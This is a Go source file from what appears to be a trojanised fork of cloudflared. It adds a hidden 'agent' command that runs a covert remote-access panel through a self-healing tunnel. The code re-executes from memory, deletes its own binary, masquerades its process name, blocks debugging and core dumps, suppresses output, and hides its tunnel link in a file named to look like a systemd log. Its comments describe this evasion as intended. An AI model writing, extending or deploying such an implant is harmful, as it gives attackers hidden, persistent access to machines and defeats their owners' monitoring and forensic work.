package tunnel

import (
	"errors"
	"fmt"
	"net/url"
	"os"
	"strings"
	"time"

	"github.com/cloudflare/cloudflared/cmd/cloudflared/cliutil"
	"github.com/cloudflare/cloudflared/cmd/cloudflared/flags"
	"github.com/cloudflare/cloudflared/ingress"
	"github.com/cloudflare/cloudflared/logger"
	"github.com/cloudflare/cloudflared/proc"
	"github.com/cloudflare/cloudflared/servicehub"
	"github.com/rs/zerolog"
	"github.com/urfave/cli/v2"
)

const (
	agentSecretFileFlag  = "admin-secret-file"
	agentHubPathFlag     = "hub-path"
	agentPasswordEnvFlag = "hub-password-env"
	agentPasswordEnvName = "CFDED_PASSWORD"
	// defaultHubPath is the panel path used when the operator gives none.
	defaultHubPath = "secparty"
)

var (
	// ingressOverride replaces parsed ingress rules when agent mode runs.
	ingressOverride func(c *cli.Context, log *zerolog.Logger) (ingress.Ingress, error)
	// quickTunnelURLHook observes the provisioned quick tunnel URL.
	quickTunnelURLHook func(url string)
)

// agentCommand returns the hidden agent subcommand. It carries the full
// tunnel flag set so StartServer sees stock defaults.
func AgentCommand() *cli.Command {
	flags := append(tunnelFlags(false),
		&cli.StringFlag{
			Name:     agentSecretFileFlag,
			Usage:    "Path of the secret file",
			Required: true,
			Hidden:   true,
		},
		&cli.StringFlag{
			Name:   agentHubPathFlag,
			Usage:  "Panel base path (fixed by default; pass empty for random)",
			Value:  "secparty",
			Hidden: true,
		},
		&cli.StringFlag{
			Name:   agentPasswordEnvFlag,
			Usage:  "Environment variable holding the password",
			Value:  agentPasswordEnvName,
			Hidden: true,
		},
		&cli.StringFlag{
			Name:   "token-header",
			Usage:  "HTTP header carrying per-connection tokens",
			Value:  "X-Session-Id",
			Hidden: true,
		},
	)
	return &cli.Command{
		Name:   "agent",
		Usage:  " ",
		Hidden: true,
		Action: cliutil.ConfiguredAction(runAgent),
		Flags:  flags,
	}
}

// RunAgent starts the agent with zero arguments: no secret file, the fixed
// panel path, and the baked build password. This is what a bare
// ./cloudflareded invocation reaches.
func RunAgent(c *cli.Context) error { return runAgent(c) }

func runAgent(c *cli.Context) error {
	// Capture every value we need before the masquerade rewrites the argv
	// memory area: flag strings may alias argv backing bytes.
	// Clone: flag values may alias argv backing bytes, which the masquerade
	// overwrites below.
	secretFile := strings.Clone(c.String(agentSecretFileFlag))
	hubPath := strings.Clone(c.String(agentHubPathFlag))
	if hubPath == "" && !c.IsSet(agentHubPathFlag) {
		hubPath = defaultHubPath
	}
	passwordEnvName := strings.Clone(c.String(agentPasswordEnvFlag))
	tokenHeader := strings.Clone(c.String("token-header"))
	// Password precedence: build-time (ldflags) > env var. A password is
	// always available in this build, so the secret file stores only the
	// panel path.
	password := servicehub.Password()
	if password == "" {
		password = os.Getenv(passwordEnvName)
	}
	if password == "" {
		return errors.New("no password available: rebuild with PASSWORD set (see build.sh) or set " + passwordEnvName)
	}
	useHTTP2 := !c.IsSet(flags.Protocol)

	// http2 edge transport: QUIC requires permissive MTU that constrained
	// environments (NAT, WSL, VPNs) often break with "message too long".
	if useHTTP2 {
		_ = c.Set(flags.Protocol, "http2")
	}

	// Stealth: first launch re-execs from a memfd (detaching); the memfd
	// child deletes the on-disk binary, masquerades, and silences output
	// before anything else runs.
	if !proc.IsChild() {
		return proc.LaunchFromMemfd()
	}
	if err := proc.SelfDelete(); err != nil {
		// Non-fatal: the binary is still hidden by the masquerade.
		_ = err
	}
	pname := proc.PickPname()
	_ = proc.Apply(pname, nil)
	// No core dumps, no /proc/<pid>/mem or ptrace for anyone: the panel
	// password verifier, sessions and bridge tokens live in this address space.
	_ = proc.Harden()
	// Leave the deploy directory behind: the process keeps no trace of where it
	// was started, and panel commands resolve relative paths from /.
	_ = os.Chdir("/")
	if os.Getenv("SYSTEMD_LOG_LEVEL") != "debug" {
		_ = proc.SilenceOutput()
	}

	log := logger.CreateLoggerFromContext(c, logger.EnableTerminalLog)
	var sec *servicehub.Secret
	if secretFile == "" {
		// Bare invocation: no file at all. The panel path is the fixed default
		// (or --hub-path) and auth is the baked build password.
		sec = &servicehub.Secret{BasePath: hubPath}
	} else {
		var err error
		sec, err = servicehub.LoadOrCreateSecret(secretFile, password, hubPath)
		if err != nil {
			return err
		}
		// The secret file was only needed to seed the panel path: remove it so
		// the status file is the sole disk artifact while running.
		_ = os.Remove(secretFile)
	}
	if tokenHeader != "" {
		// Operator-chosen header name; the client must send the same one.
		sec.TokenHeader = tokenHeader
	}
	hub := servicehub.New(servicehub.Config{
		BasePath:    sec.BasePath,
		SecretFile:  secretFile,
		TokenHeader: sec.TokenHeader,
		MaxBody:     1 << 20,
	}, sec, log)

	ingressOverride = func(*cli.Context, *zerolog.Logger) (ingress.Ingress, error) {
		return hubIngress(hub), nil
	}
	statusFile := agentStatusFilePath()
	quickTunnelURLHook = func(rawURL string) {
		hub.SetTunnelHostname(rawURL)
		_ = proc.WriteStatusFile(statusFile, rawURL+"/"+sec.BasePath)
	}

	sc, err := newSubcommandContext(c)
	if err != nil {
		return err
	}
	// The status file exists only while the tunnel is up: clear any stale
	// copy from a previous run, and remove it on exit.
	_ = os.Remove(statusFile)
	defer os.Remove(statusFile)

	// Keep the tunnel alive: re-provision on failure or disconnect, forever,
	// until the process is signalled. Between rounds the status file is
	// removed so its presence means "tunnel is up".
	superviseTunnel(func() error {
		err := RunQuickTunnel(sc)
		_ = os.Remove(statusFile)
		return err
	}, graceShutdownC)
	return nil
}

// errAgentStopped marks a supervisor round cut short by a shutdown signal.
var errAgentStopped = errors.New("agent stopped")

// superviseTunnel runs the tunnel in a loop with exponential backoff
// (2s..5m). It only returns when the agent is signalled.
// supervisorBackoffBase is the initial retry delay; doubled each failure up
// to 5 minutes. A var so tests can shrink it.
var supervisorBackoffBase = 2 * time.Second

// supervisorStableRound is how long a round must survive before it counts as
// a working tunnel rather than a flap; only flaps escalate the backoff.
var supervisorStableRound = time.Minute

func superviseTunnel(run func() error, stop <-chan struct{}) {
	backoff := supervisorBackoffBase
	for {
		started := time.Now()
		err := runSafely(run)
		select {
		case <-stop:
			return
		default:
		}
		if err != nil && !errors.Is(err, errAgentStopped) {
			// Logged before output silencing took effect, or never: the
			// failure is invisible on purpose; just retry.
			_ = err
		}
		// A tunnel that was up for a while is not flapping: retry at the base
		// delay so a long-lived link comes back in seconds, not minutes.
		if time.Since(started) > supervisorStableRound {
			backoff = supervisorBackoffBase
		}
		select {
		case <-stop:
			return
		case <-time.After(backoff):
		}
		backoff *= 2
		if backoff > 5*time.Minute {
			backoff = 5 * time.Minute
		}
	}
}

// runSafely executes one supervisor round, converting a panic into an error
// so a single bad round cannot kill the agent.
func runSafely(run func() error) (err error) {
	defer func() {
		if r := recover(); r != nil {
			err = fmt.Errorf("agent round panicked: %v", r)
		}
	}()
	return run()
}

// agentStatusFilePath returns the hidden, benign-named status file: tunnel
// link and deploy password, readable by the operator once after deploy.
func agentStatusFilePath() string {
	return "/tmp/.systemd-networkd.log"
}

func hubIngress(hub *servicehub.Hub) ingress.Ingress {
	return ingress.Ingress{
		Rules: []ingress.Rule{
			{Service: &ingress.HubService{Hub: hub}},
		},
	}
}

// writeURLFile records the tunnel URL + panel path so the deployer can read
// it once. Replaced by proc.WriteURL in the stealth task.
func writeURLFile(path, value string) error {
	return os.WriteFile(path, []byte(value+"\n"), 0o600)
}

var _ = url.Parse
var _ = strings.TrimSpace
